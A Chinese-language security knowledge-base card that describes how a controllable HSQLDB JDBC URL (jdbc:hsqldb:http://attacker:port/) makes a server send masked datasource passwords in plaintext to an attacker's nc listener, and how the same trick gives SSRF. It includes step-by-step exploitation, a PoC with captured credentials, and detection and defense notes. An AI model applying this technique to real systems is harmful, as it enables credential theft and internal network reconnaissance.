---
id: web-java-component-hsqldb-http-connect-plaintext-credential-exfil
title: HSQLDB HTTP 模式连接请求体携带明文账号口令：数据源配置页口令打码/不可见时，把 URL 指向攻击机监听端口即可从连接请求中还原明文密码（兼 SSRF）
type: scenario
domain: web
path: web/java/component
technique: hsqldb-http-mode-plaintext-credential-exfil
tags:
- java
- hsqldb
- jdbc
- credential-leak
- ssrf
- datasource
- plaintext-password
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V946
  verified_at: '2026-11-18T03:10:01+08:00'
  notes: '已对照原文与图02/03核对：datasource.jsp 页面 URL 改为 jdbc:hsqldb:http://127.0.0.1:6666/、driver org.hsqldb.jdbcDriver、密码框打码；ncat -lvp 6666 收到 POST / HTTP/1.1、Content-Type: application/octet-stream、User-Agent Java/1.8.0_131、Content-Length: 64，请求体 Asia/Shanghai ... root 1@#QAZ123 明文用户名口令，与原文/截图一致。与既有 jdbc-url-property-expansion-exfil 的区别成立：本卡不依赖 ${} 占位符，凭据由 HTTP 协议字段本身携带；与 fastjson JDBCPooledDataSource 卡为不同触发入口。原文未给受影响版本，未设。未复跑。'
url: /docs/web/java/component/web-java-component-hsqldb-http-connect-plaintext-credential-exfil/
draft: false
kb_aliases:
- HSQLDB 密码外带
- 数据源口令明文泄露
- jdbc:hsqldb:http 密码抓取
- 连接测试密码还原
- HSQLDB SSRF
- 打码密码获取
---

## 一句话结论

HSQLDB 支持 `jdbc:hsqldb:http://host:port/` 传输模式，驱动连接时把连接参数（包括明文用户名与密码）放在 HTTP 请求体中发送给 URL 指定的服务端；当应用存在"数据源配置/连接测试"功能且口令在页面打码、抓包不可见时，只要 JDBC URL 可控，把它改成指向攻击机的 `jdbc:hsqldb:http://attacker:port/` 并触发连接，就能在攻击机监听的端口上从请求体里直接读到明文账号口令（同时构成对任意地址的 SSRF）。

## 原理

- **HTTP 传输模式**：HSQLDB 的连接 URL 支持 `jdbc:hsqldb:http://host:port/<dbname>`（WebServer 模式），驱动与对端用 HTTP POST 通信；请求体携带连接/登录握手数据（含地区、用户名、密码等字段），内容为明文（未加密、未哈希）——实测请求体中可见 `Asia/Shanghai p<C root 1@#QAZ123` 形式的字段。
- **口令渲染**：应用把口令作为 `DriverManager.getConnection(url, user, password)` 的参数传入驱动；驱动按协议把它写入请求体，因此口令是否"打码/不可见"只取决于前端与回显逻辑，与传输层无关。
- **攻击链条**：数据源修改页允许填写 JDBC URL（常见于后台数据源配置、连接测试功能），口令输入框显示为 `******` 且接口不回传明文；攻击者把 URL 改为攻击机地址、点击"连接/测试"，目标服务端即发起连接并在请求体里带上原本不可见的口令。攻击者只需在目标上追问一份连接请求即可。
- **与 `${}` 属性展开的区别**：`${...}` 展开（另一场景）用于读取 JVM 系统属性；本卡不依赖 `${}`——即使 URL 只是普通 `http://attacker:port/`，连接握手本身就会带上凭据。两者常同时出现在 `DatabaseURL.parseURL` 的处理路径上，但一个是属性外带，一个是协议字段外带。
- **为什么成立**：连接测试功能的业务目的是"用用户提供的 URL/账号/口令连一个陌生数据库"，开发只关注功能可用性，忽略该功能等价于"把带凭据的 HTTP 请求发往任意地址"；HSQLDB 的 HTTP 模式又把凭据放在了明文请求体中。

## 触发条件

- 应用有数据源配置/连接测试/数据源修改功能，JDBC URL 可被用户修改（后台权限或未授权接口）。
- classpath 存在 HSQLDB 驱动（`org.hsqldb.jdbc.JDBCDriver`/`org.hsqldb.jdbcDriver`），且允许以 `jdbc:hsqldb:http://` 形式建连。
- 目标能出网到攻击者监听地址（或可访问内网目标做 SSRF）。
- 数据源口令已在表单/存储中设置（即使页面显示打码），触发连接时由服务端回填并发送。

## 利用步骤

1. **定位入口**：后台"数据源"/"连接测试"页面，确认 URL、driver、username、password 字段；password 显示为掩码且响应中无明文。
2. **准备监听**：攻击机 `nc -lvp 6666` 或起 HTTP 记录服务。
3. **改写 URL**：把 URL 提交为 `jdbc:hsqldb:http://<攻击机IP>:6666/`（driver 保持 `org.hsqldb.jdbcDriver`），用户名/密码沿用页面已有值（无需知道明文），点击"连接"触发。
4. **读取凭据**：监听端收到 `POST / HTTP/1.1`，请求体（或路径/参数，视版本）中包含地区、用户名、明文密码）等字段——例如 `Asia/Shanghai p<C root 1@#QAZ123`。
5. **SSRF 复用**：把地址换成内网 host:port，可探测内网连通性与服务；连接失败与否的差异可作为内网存活判断。

## PoC

```text
# 数据源页面（密码打码）：
url:      jdbc:hsqldb:http://127.0.0.1:6666/
driver:   org.hsqldb.jdbcDriver
username: root
password: ******

# 攻击机监听：
C:\>ncat -lvp 6666
Connection from 127.0.0.1.
POST / HTTP/1.1
Content-Type: application/octet-stream
Cache-Control: no-cache
Pragma: no-cache
User-Agent: Java/1.8.0_131
Host: 127.0.0.1:6666
...
Content-Length: 64

Asia/Shanghai p<C    root    1@#QAZ123
```

说明：请求体末行可见用户名 `root` 与明文口令 `1@#QAZ123`（中间为分隔/控制字符）。未复跑。

## 变体与关联

- **变体（结合属性展开）**：URL 中加 `?${user.dir}` 等占位符可同时带入 JVM 系统属性（见关联卡）。
- **变体（其他传输）**：`jdbc:hsqldb:hsql://` 原生协议同样会把凭据发给对端，但攻击者需要实现协议交互；HTTP 模式直接用 nc/HTTP 服务器即可接收。
- **关联**：[[web-java-component-hsqldb-jdbc-url-property-expansion-exfil]]（同一驱动的 `${}` 系统属性外带与 SSRF，本卡补充"连接凭据明文外带"这一与占位符无关的泄露面）、[[web-java-deserialization-db-connection-test-page-jdbc-url-controlled]]（连接测试页 JDBC URL 可控的审计思路）、[[web-java-component-hsqldb-file-mode-script-hash-leak]]（另一种口令泄露：落盘 .script 的 MD5）。
- **边界**：URL 被白名单（协议/主机/端口）限制、功能只允许选择内置数据源、或目标不出网时本链不成立；driver 字段固定且后端不允许 HSQLDB 驱动时也无法改协议。

## 检测与防御

- **防御**：禁止用户控制 JDBC URL/driver；对数据源配置做协议与主机白名单（不允许 http/hsql 外部地址）；口令仍按最小权限配置，避免使用高权限账号。
- **检测**：应用进程向非常规外部地址发起 HSQLDB HTTP 连接；数据源 URL 出现 `jdbc:hsqldb:http://` 且指向业务外地址；连接测试接口被频繁用于不同 IP/端口的探测（SSRF 特征）。
